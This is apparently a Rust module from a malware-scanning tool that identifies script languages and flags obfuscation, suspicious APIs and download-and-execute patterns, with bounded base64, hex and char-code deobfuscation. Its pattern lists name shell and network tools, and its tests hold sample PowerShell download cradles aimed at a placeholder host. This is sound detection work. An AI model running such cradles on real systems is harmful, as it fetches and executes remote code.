//! Script language identification and suspicious pattern analysis.
//!
//! Pattern checks only run once a language is established (shebang,
//! extension, or a strong content marker), which keeps ordinary prose that
//! merely mentions `eval(` from being treated as a script.

use std::fmt;
use std::path::Path;

use serde::Serialize;

use crate::indicator::{Indicator, IndicatorKind};

const MAX_INTERPRETER_LENGTH: usize = 128;
const MIN_ENCODED_RUN: usize = 256;
/// Shortest encoded run worth decoding during deobfuscation.
const MIN_DECODE_RUN: usize = 32;
/// Total bytes of decoded text kept per file across all layers.
const MAX_DEOBFUSCATED_BYTES: usize = 64 * 1024;
/// Maximum characters produced by one char-code expression.
const MAX_DECODED_CHARS: usize = 4096;
/// Minimum decoded length before a layer is considered meaningful.
const MIN_DECODED_LEN: usize = 8;

const OBFUSCATION_PATTERNS: &[&str] = &[
    "invoke-expression",
    "iex(",
    "iex ",
    "frombase64string",
    "base64 -d",
    "atob(",
    "eval(",
    "fromcharcode(",
    "-encodedcommand",
    "-enc ",
];

const SUSPICIOUS_API_PATTERNS: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "net.webclient",
    "invoke-webrequest",
    "start-bitstransfer",
    "wscript.shell",
    "createobject(",
    "child_process",
    "os.system",
    "subprocess.",
    "/dev/tcp/",
    "mshta",
    "regsvr32",
    "rundll32",
];

const DOWNLOAD_TOKENS: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "invoke-webrequest",
    "net.webclient",
    "curl ",
    "wget ",
];

const EXECUTION_TOKENS: &[&str] = &[
    "invoke-expression",
    "iex",
    "start-process",
    "| sh",
    "| bash",
    "eval(",
    "exec(",
];

/// Script language inferred from a shebang, extension, or content marker.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ScriptLanguage {
    Shell,
    PowerShell,
    Python,
    Perl,
    Ruby,
    JavaScript,
    Php,
    Batch,
    VbScript,
    Unknown,
}

impl ScriptLanguage {
    /// Lowercase identifier used in reports.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Shell => "shell",
            Self::PowerShell => "powershell",
            Self::Python => "python",
            Self::Perl => "perl",
            Self::Ruby => "ruby",
            Self::JavaScript => "javascript",
            Self::Php => "php",
            Self::Batch => "batch",
            Self::VbScript => "vbscript",
            Self::Unknown => "unknown",
        }
    }
}

impl fmt::Display for ScriptLanguage {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Shell => f.write_str("Shell"),
            Self::PowerShell => f.write_str("PowerShell"),
            Self::Python => f.write_str("Python"),
            Self::Perl => f.write_str("Perl"),
            Self::Ruby => f.write_str("Ruby"),
            Self::JavaScript => f.write_str("JavaScript"),
            Self::Php => f.write_str("PHP"),
            Self::Batch => f.write_str("Batch"),
            Self::VbScript => f.write_str("VBScript"),
            Self::Unknown => f.write_str("Unknown"),
        }
    }
}

/// How the script language was determined.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum ScriptDetectionSource {
    Shebang,
    Extension,
    Content,
}

impl ScriptDetectionSource {
    /// Lowercase identifier used in reports.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Shebang => "shebang",
            Self::Extension => "extension",
            Self::Content => "content",
        }
    }
}

/// Script facts reported by the analyzer.
#[derive(Debug, Clone, Serialize)]
pub struct ScriptInfo {
    /// Identified language.
    pub language: ScriptLanguage,
    /// Evidence used for the identification.
    pub detected_by: ScriptDetectionSource,
    /// Interpreter from the shebang, when present.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub interpreter: Option<String>,
}

pub(crate) struct ScriptAnalysis {
    pub info: ScriptInfo,
    pub indicators: Vec<Indicator>,
}

pub(crate) fn analyze(header: &[u8], path: Option<&Path>) -> Option<ScriptAnalysis> {
    let text = String::from_utf8_lossy(header);
    let (language, detected_by, interpreter) = detect_language(&text, path)?;
    let lower = text.to_ascii_lowercase();
    let mut indicators = Vec::new();

    if let Some(needle) = first_contained(&lower, OBFUSCATION_PATTERNS) {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptObfuscation,
            format!("script contains '{needle}'"),
        ));
    }
    if let Some(needle) = first_contained(&lower, SUSPICIOUS_API_PATTERNS) {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptSuspiciousApi,
            format!("script references '{needle}'"),
        ));
    }
    if first_contained(&lower, DOWNLOAD_TOKENS).is_some()
        && first_contained(&lower, EXECUTION_TOKENS).is_some()
    {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptDownloadExecute,
            "script combines download and execution primitives",
        ));
    }
    let encoded_run = longest_base64_run(&text);
    if encoded_run >= MIN_ENCODED_RUN {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptEncodedContent,
            format!("script contains a base64-like run of {encoded_run} characters"),
        ));
    }

    // Static deobfuscation: decode bounded layers and feed them through the
    // same indicator checks. Only one level is decoded and decoded text is
    // never re-decoded, so pathological nesting cannot recurse.
    for (encoding, decoded) in decoded_layers(&text) {
        let decoded_lower = decoded.to_ascii_lowercase();
        if let Some(needle) = first_contained(&decoded_lower, OBFUSCATION_PATTERNS) {
            push_unique(
                &mut indicators,
                IndicatorKind::ScriptObfuscation,
                format!("{encoding}-decoded layer contains '{needle}'"),
            );
        }
        if let Some(needle) = first_contained(&decoded_lower, SUSPICIOUS_API_PATTERNS) {
            push_unique(
                &mut indicators,
                IndicatorKind::ScriptSuspiciousApi,
                format!("{encoding}-decoded layer references '{needle}'"),
            );
        }
        if first_contained(&decoded_lower, DOWNLOAD_TOKENS).is_some()
            && first_contained(&decoded_lower, EXECUTION_TOKENS).is_some()
        {
            push_unique(
                &mut indicators,
                IndicatorKind::ScriptDownloadExecute,
                format!("{encoding}-decoded layer combines download and execution"),
            );
        }
    }

    Some(ScriptAnalysis {
        info: ScriptInfo {
            language,
            detected_by,
            interpreter,
        },
        indicators,
    })
}

fn detect_language(
    text: &str,
    path: Option<&Path>,
) -> Option<(ScriptLanguage, ScriptDetectionSource, Option<String>)> {
    if let Some((interpreter, language)) = from_shebang(text) {
        return Some((language, ScriptDetectionSource::Shebang, Some(interpreter)));
    }
    if let Some(path) = path
        && let Some(language) = from_extension(path)
    {
        return Some((language, ScriptDetectionSource::Extension, None));
    }
    if let Some(language) = from_content(text) {
        return Some((language, ScriptDetectionSource::Content, None));
    }
    None
}

fn from_shebang(text: &str) -> Option<(String, ScriptLanguage)> {
    let first_line = text.lines().next()?;
    let line = first_line.strip_prefix("#!")?.trim();
    if line.is_empty() {
        return None;
    }
    let mut parts = line.split_whitespace();
    let mut interpreter = parts.next()?;
    if Path::new(interpreter)
        .file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| name == "env")
        && let Some(next) = parts.next()
    {
        interpreter = next;
    }
    let language = language_from_interpreter(interpreter)?;
    let interpreter: String = interpreter.chars().take(MAX_INTERPRETER_LENGTH).collect();
    Some((interpreter, language))
}

fn language_from_interpreter(interpreter: &str) -> Option<ScriptLanguage> {
    let name = Path::new(interpreter)
        .file_name()?
        .to_str()?
        .to_ascii_lowercase();
    let base = name
        .split(|character: char| character.is_ascii_digit())
        .next()
        .unwrap_or(&name);
    match base {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" => Some(ScriptLanguage::Shell),
        "python" => Some(ScriptLanguage::Python),
        "perl" => Some(ScriptLanguage::Perl),
        "ruby" => Some(ScriptLanguage::Ruby),
        "node" | "nodejs" => Some(ScriptLanguage::JavaScript),
        "php" => Some(ScriptLanguage::Php),
        "pwsh" | "powershell" => Some(ScriptLanguage::PowerShell),
        _ => None,
    }
}

fn from_extension(path: &Path) -> Option<ScriptLanguage> {
    let extension = path.extension()?.to_str()?.to_ascii_lowercase();
    match extension.as_str() {
        "sh" | "bash" | "zsh" | "ksh" | "fish" => Some(ScriptLanguage::Shell),
        "ps1" | "psm1" | "psd1" => Some(ScriptLanguage::PowerShell),
        "py" | "pyw" => Some(ScriptLanguage::Python),
        "pl" | "pm" => Some(ScriptLanguage::Perl),
        "rb" => Some(ScriptLanguage::Ruby),
        "js" | "mjs" | "cjs" | "jsx" => Some(ScriptLanguage::JavaScript),
        "php" => Some(ScriptLanguage::Php),
        "bat" | "cmd" => Some(ScriptLanguage::Batch),
        "vbs" | "vbe" => Some(ScriptLanguage::VbScript),
        _ => None,
    }
}

fn from_content(text: &str) -> Option<ScriptLanguage> {
    let trimmed = text
        .trim_start_matches('\u{feff}')
        .trim_start()
        .to_ascii_lowercase();
    // Only strong, start-of-file markers are trusted. Substring markers such
    // as "wscript." or "$psversiontable" match ordinary source code that
    // merely mentions those APIs, which caused false positives.
    if trimmed.starts_with("@echo off") {
        Some(ScriptLanguage::Batch)
    } else if trimmed.starts_with("<?php") {
        Some(ScriptLanguage::Php)
    } else {
        None
    }
}

fn first_contained<'a>(text: &str, needles: &[&'a str]) -> Option<&'a str> {
    needles.iter().copied().find(|needle| text.contains(needle))
}

/// Adds an indicator unless one of the same kind already exists.
fn push_unique(indicators: &mut Vec<Indicator>, kind: IndicatorKind, description: String) {
    if !indicators.iter().any(|indicator| indicator.kind == kind) {
        indicators.push(Indicator::new(kind, description));
    }
}

/// Decodes bounded, best-effort obfuscation layers in `text`.
///
/// Supports base64 runs, `\xNN` escape sequences, and char-code expressions
/// (`String.fromCharCode(...)` / `[char[]](...)`). Every result is capped by
/// [`MAX_DEOBFUSCATED_BYTES`] in total and must look like printable text.
fn decoded_layers(text: &str) -> Vec<(&'static str, String)> {
    let mut layers = Vec::new();
    let mut budget = MAX_DEOBFUSCATED_BYTES;

    // Base64: decode every sufficiently long run within the budget.
    let mut run = String::new();
    for character in text.chars().chain(std::iter::once(' ')) {
        if character.is_ascii_alphanumeric() || matches!(character, '+' | '/' | '=') {
            run.push(character);
            continue;
        }
        if run.len() >= MIN_DECODE_RUN
            && budget > 0
            && let Some(decoded) = decode_base64(&run)
        {
            let take = decoded.len().min(budget);
            if let Ok(layer) = std::str::from_utf8(&decoded[..take])
                && layer.len() >= MIN_DECODED_LEN
                && is_mostly_printable(layer)
            {
                budget -= take;
                layers.push(("base64", layer.to_string()));
            }
        }
        run.clear();
    }

    if let Some(layer) = decode_hex_escapes(text)
        && layer.len() <= budget
    {
        budget -= layer.len();
        layers.push(("hex-escape", layer));
    }

    if let Some(layer) = decode_char_codes(text)
        && layer.len() <= budget
    {
        layers.push(("char-code", layer));
    }

    layers
}

/// Decodes standard base64, ignoring padding. Returns `None` on bad input.
fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let mut output = Vec::with_capacity(input.len() * 3 / 4);
    let mut buffer = 0u32;
    let mut bits = 0u32;
    for byte in input.bytes() {
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' => break,
            _ => return None,
        } as u32;
        buffer = (buffer << 6) | value;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            output.push((buffer >> bits) as u8);
        }
    }
    Some(output)
}

/// Returns `true` when at least 85% of characters are printable text.
fn is_mostly_printable(text: &str) -> bool {
    let total = text.chars().count();
    if total == 0 {
        return false;
    }
    let printable = text
        .chars()
        .filter(|character| {
            character.is_ascii_graphic() || matches!(character, ' ' | '\n' | '\r' | '\t')
        })
        .count();
    printable * 100 >= total * 85
}

fn hex_value(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        _ => None,
    }
}

/// Decodes consecutive `\xNN` escapes into text.
fn decode_hex_escapes(text: &str) -> Option<String> {
    let bytes = text.as_bytes();
    let mut output = String::new();
    let mut index = 0;
    let mut decoded = 0;
    while index + 3 < bytes.len() {
        if bytes[index] == b'\\'
            && matches!(bytes[index + 1], b'x' | b'X')
            && let (Some(high), Some(low)) =
                (hex_value(bytes[index + 2]), hex_value(bytes[index + 3]))
        {
            output.push((high * 16 + low) as char);
            decoded += 1;
            index += 4;
            continue;
        }
        index += 1;
    }
    (decoded >= MIN_DECODED_LEN).then_some(output)
}

/// Decodes `String.fromCharCode(...)` / `[char[]](...)` expressions.
fn decode_char_codes(text: &str) -> Option<String> {
    let lower = text.to_ascii_lowercase();
    let (start, _) = ["fromcharcode(", "[char[]]("].iter().find_map(|marker| {
        lower
            .find(marker)
            .map(|index| (index + marker.len(), *marker))
    })?;
    let rest = &text[start..];
    let end = rest.find(')')?;
    let mut output = String::new();
    for part in rest[..end].split(',') {
        if output.chars().count() >= MAX_DECODED_CHARS {
            break;
        }
        let part = part.trim();
        let value = if let Some(hex) = part.strip_prefix("0x") {
            u32::from_str_radix(hex, 16).ok()?
        } else {
            part.parse::<u32>().ok()?
        };
        output.push(char::from_u32(value)?);
    }
    (output.chars().count() >= MIN_DECODED_LEN).then_some(output)
}

fn longest_base64_run(text: &str) -> usize {
    let mut longest = 0;
    let mut current = 0;
    for byte in text.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'=') {
            current += 1;
            longest = longest.max(current);
        } else {
            current = 0;
        }
    }
    longest
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use super::{ScriptDetectionSource, ScriptLanguage, analyze, longest_base64_run};
    use crate::indicator::IndicatorKind;

    #[test]
    fn detects_shebang_interpreter() {
        let analysis = analyze(b"#!/usr/bin/env bash\necho hi\n", None).unwrap();
        assert_eq!(analysis.info.language, ScriptLanguage::Shell);
        assert_eq!(analysis.info.detected_by, ScriptDetectionSource::Shebang);
        assert_eq!(analysis.info.interpreter.as_deref(), Some("bash"));
        assert!(analysis.indicators.is_empty());
    }

    #[test]
    fn detects_extension() {
        let analysis = analyze(b"Write-Host hello", Some(Path::new("test.ps1"))).unwrap();
        assert_eq!(analysis.info.language, ScriptLanguage::PowerShell);
        assert_eq!(analysis.info.detected_by, ScriptDetectionSource::Extension);
    }

    #[test]
    fn detects_content_markers() {
        let analysis = analyze(b"@echo off\necho hello\n", None).unwrap();
        assert_eq!(analysis.info.language, ScriptLanguage::Batch);
        assert_eq!(analysis.info.detected_by, ScriptDetectionSource::Content);
    }

    #[test]
    fn flags_powershell_download_and_execute() {
        let content = br#"$client = New-Object Net.WebClient
$data = $client.DownloadString('http://example.invalid/payload')
Invoke-Expression $data"#;
        let analysis = analyze(content, Some(Path::new("loader.ps1"))).unwrap();
        let kinds: Vec<IndicatorKind> = analysis.indicators.iter().map(|i| i.kind).collect();
        assert!(kinds.contains(&IndicatorKind::ScriptObfuscation));
        assert!(kinds.contains(&IndicatorKind::ScriptSuspiciousApi));
        assert!(kinds.contains(&IndicatorKind::ScriptDownloadExecute));
    }

    #[test]
    fn flags_long_encoded_blob() {
        let content = format!("$payload = '{}'", "QUJD".repeat(80));
        let analysis = analyze(content.as_bytes(), Some(Path::new("loader.ps1"))).unwrap();
        assert!(
            analysis
                .indicators
                .iter()
                .any(|i| i.kind == IndicatorKind::ScriptEncodedContent)
        );
    }

    #[test]
    fn clean_script_has_no_indicators() {
        let analysis = analyze(b"#!/bin/sh\necho hello\n", None).unwrap();
        assert!(analysis.indicators.is_empty());
    }

    #[test]
    fn prose_is_not_a_script() {
        assert!(analyze(b"Remember to call eval() only on trusted input.", None).is_none());
    }

    #[test]
    fn base64_run_length_is_bounded_by_separators() {
        assert_eq!(longest_base64_run("abc def"), 3);
        assert_eq!(longest_base64_run("AA+/=="), 6);
    }

    fn base64_encode(input: &str) -> String {
        const ALPHABET: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes = input.as_bytes();
        let mut output = String::new();
        for chunk in bytes.chunks(3) {
            let b = [
                chunk[0],
                chunk.get(1).copied().unwrap_or(0),
                chunk.get(2).copied().unwrap_or(0),
            ];
            let triple = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
            output.push(ALPHABET[(triple >> 18) as usize & 63] as char);
            output.push(ALPHABET[(triple >> 12) as usize & 63] as char);
            output.push(if chunk.len() > 1 {
                ALPHABET[(triple >> 6) as usize & 63] as char
            } else {
                '='
            });
            output.push(if chunk.len() > 2 {
                ALPHABET[triple as usize & 63] as char
            } else {
                '='
            });
        }
        output
    }

    #[test]
    fn base64_layer_feeds_existing_indicators() {
        let payload = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/x')";
        let encoded = base64_encode(payload);
        let content = format!(
            "$cmd = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{encoded}'))\nWrite-Host $cmd"
        );
        let analysis = analyze(content.as_bytes(), Some(Path::new("loader.ps1"))).unwrap();
        let kinds: Vec<IndicatorKind> = analysis.indicators.iter().map(|i| i.kind).collect();
        assert!(kinds.contains(&IndicatorKind::ScriptSuspiciousApi));
        assert!(kinds.contains(&IndicatorKind::ScriptDownloadExecute));
        assert!(
            analysis
                .indicators
                .iter()
                .any(|indicator| indicator.description.contains("base64-decoded layer"))
        );
    }

    #[test]
    fn hex_escape_layer_feeds_existing_indicators() {
        // "invoke-expression" as \xNN escapes; no direct obfuscation token.
        let hex = "invoke-expression"
            .bytes()
            .map(|byte| format!("\\x{byte:02x}"))
            .collect::<String>();
        let content = format!("$s = \"{hex}\"\n& $s");
        let analysis = analyze(content.as_bytes(), Some(Path::new("loader.ps1"))).unwrap();
        assert!(analysis.indicators.iter().any(|indicator| indicator.kind
            == IndicatorKind::ScriptObfuscation
            && indicator.description.contains("hex-escape-decoded layer")));
    }

    #[test]
    fn char_code_layer_feeds_existing_indicators() {
        let codes = "invoke-expression"
            .chars()
            .map(|character| (character as u32).to_string())
            .collect::<Vec<_>>()
            .join(",");
        let content = format!("$c = [char[]]({codes})\n& (-join $c)");
        let analysis = analyze(content.as_bytes(), Some(Path::new("loader.ps1"))).unwrap();
        assert!(analysis.indicators.iter().any(|indicator| indicator.kind
            == IndicatorKind::ScriptObfuscation
            && indicator.description.contains("char-code-decoded layer")));
    }

    #[test]
    fn deobfuscation_output_is_bounded() {
        let big = format!("$x = '{}'", "QUJD".repeat(200_000));
        let layers = super::decoded_layers(&big);
        let total: usize = layers.iter().map(|(_, text)| text.len()).sum();
        assert!(total <= super::MAX_DEOBFUSCATED_BYTES, "total {total}");
    }

    #[test]
    fn prose_mentioning_encodings_is_not_a_script() {
        assert!(
            analyze(
                b"The docs explain String.fromCharCode(65, 66) and base64.",
                None
            )
            .is_none()
        );
    }
}
